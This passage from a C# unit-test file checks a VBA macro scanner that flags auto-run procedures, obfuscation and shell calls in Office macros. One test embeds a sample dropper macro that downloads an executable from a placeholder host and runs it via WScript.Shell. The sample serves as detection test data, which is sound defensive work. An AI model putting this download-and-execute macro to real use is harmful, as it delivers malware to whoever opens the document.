    }

    [TestMethod]
    [Requirement("FR-VBA-161")]
    public void ProcedureRules_ReportEachProcedureOnItsOwnLine()
    {
        string source = string.Join(
            "\r\n",
            "Attribute VB_Name = \"Module1\"",
            "Public Sub Auto_Open()",
            "End Sub",
            "",
            "Private Sub OnSlideShowTerminate()",
            "End Sub");

        Assert.AreEqual(
            "VBAR001@2:Public Sub Auto_Open|VBAR002@5:Private Sub OnSlideShowTerminate",
            Describe(ScanDefault(source)));
    }

    [TestMethod]
    [Requirement("FR-VBA-164")]
    public void ChrRule_CountsCallsAcrossLineContinuationsAndReportsTheFirstLine()
    {
        string source = string.Join(
            "\r\n",
            "x = 1",
            "s = Chr(1) & Chr(2) & Chr(3) & Chr(4) & _",
            "    Chr(5) & Chr(6) & Chr(7) & Chr(8)");

        MacroFinding finding = Assert.ContainsSingle(ScanDefault(source).Findings);

        Assert.AreEqual("VBAR021", finding.RuleId);
        Assert.AreEqual(2, finding.Line);
    }

    [TestMethod]
    [Requirement("FR-VBA-164")]
    public void Base64Rule_ReportsALiteralOnAContinuedLineAtTheLineOfTheLiteral()
    {
        string literal = Repeat(s_block, 72);
        string source = "p = x & _\r\n    \"" + literal + "\"";

        MacroFinding finding = Assert.ContainsSingle(ScanDefault(source).Findings);

        Assert.AreEqual("VBAR022", finding.RuleId);
        Assert.AreEqual(2, finding.Line);
        Assert.AreEqual("\"" + literal + "\"", finding.MatchedText);
    }

    [TestMethod]
    [Requirement("FR-VBA-162")]
    public void ShellRules_ReportAProcessStartedThroughAnObjectOnceForEachRule()
    {
        string source = string.Join(
            "\r\n",
            "Set sh = CreateObject(\"WScript.Shell\")",
            "sh.Run \"calc\", 0",
            "Set p = sh.Exec(\"calc\")");

        Assert.AreEqual(
            "VBAR005@1:CreateObject(\"WScript.Shell\"|VBAR008@2:.Run|VBAR007@3:.Exec",
            Describe(ScanDefault(source)));
    }

    // ---- a whole macro, determinism and a benign macro

    [TestMethod]
    [Requirement("FR-VBA-203")]
    public void Scan_OfADropperMacroGivesTheFindingsInOrderAndIsRepeatable()
    {
        string source = string.Join(
            "\r\n",
            "Option Explicit",
            "Private Declare PtrSafe Function URLDownloadToFileA Lib \"urlmon\" Alias \"URLDownloadToFileA\" (ByVal a As Long, ByVal u As String, ByVal f As String, ByVal r As Long, ByVal c As Long) As Long",
            "Sub Auto_Open()",
            "    Dim sh As Object",
            "    Set sh = CreateObject(\"WScript.Shell\")",
            "    URLDownloadToFileA 0, \"http://x/y.exe\", \"c:\\y.exe\", 0, 0",
            "    sh.Run \"c:\\y.exe\", 0",
            "End Sub");

        string first = Describe(ScanDefault(source));
        string second = Describe(ScanDefault(source));

        const string Declaration = "Private Declare PtrSafe Function URLDownloadToFileA Lib \"urlmon\" Alias \"URLDownloadToFileA\"";
        Assert.AreEqual(
            "VBAR017@2:" + Declaration + "|VBAR030@2:" + Declaration + "|VBAR014@2:URLDownloadToFileA|VBAR001@3:Sub Auto_Open"
            + "|VBAR005@5:CreateObject(\"WScript.Shell\"|VBAR014@6:URLDownloadToFileA|VBAR008@7:.Run",
            first);
        Assert.AreEqual(first, second);
    }

    [TestMethod]
    [Requirement("TR-VBA-006")]
    public void Scan_OfAnOrdinaryFormattingMacroGivesNoFindings()
    {
        string source = string.Join(
            "\r\n",
            "Option Explicit",
            "Sub FormatSlides()",
            "    Dim s As Slide",
            "    Dim text As String",
            "    text = \"Line one\" & Chr(13) & Chr(10) & \"Line two\"",
            "    For Each s In ActivePresentation.Slides",
            "        s.Shapes(1).TextFrame.TextRange.Text = \"Title \" & s.SlideIndex",
            "        s.FollowMasterBackground = msoTrue",
            "    Next s",
            "    MsgBox \"Done: \" & text",
            "End Sub");

        Assert.IsEmpty(ScanDefault(source).Findings);
    }

    [TestMethod]
    [Requirement("FR-VBA-161")]
    public void Scan_ProjectAppliesModuleKindsToEventHandlers()
    {
        var project = new VbaProject();
        VbaStandardModule standard = project.Modules.AddStandardModule("Module1");
        VbaClassModule events = project.Modules.AddClassModule("AppEvents");
        standard.SourceCode = "Sub Auto_Open()\r\nEnd Sub\r\nSub App_Name()\r\nEnd Sub\r\n";
        events.SourceCode = "Sub Auto_Open()\r\nEnd Sub\r\nSub App_PresentationOpen()\r\nEnd Sub\r\n";

        MacroScanResult result = MacroScanner.Scan(project);

        Assert.AreEqual(
            "Module1:VBAR001:1|AppEvents:VBAR003:3",
            string.Join('|', result.Findings.Select(f => f.ModuleName + ":" + f.RuleId + ":" + f.Line)));
        Assert.AreEqual(MacroRuleTable.Default.Version, result.RuleTableVersion);
    }
}
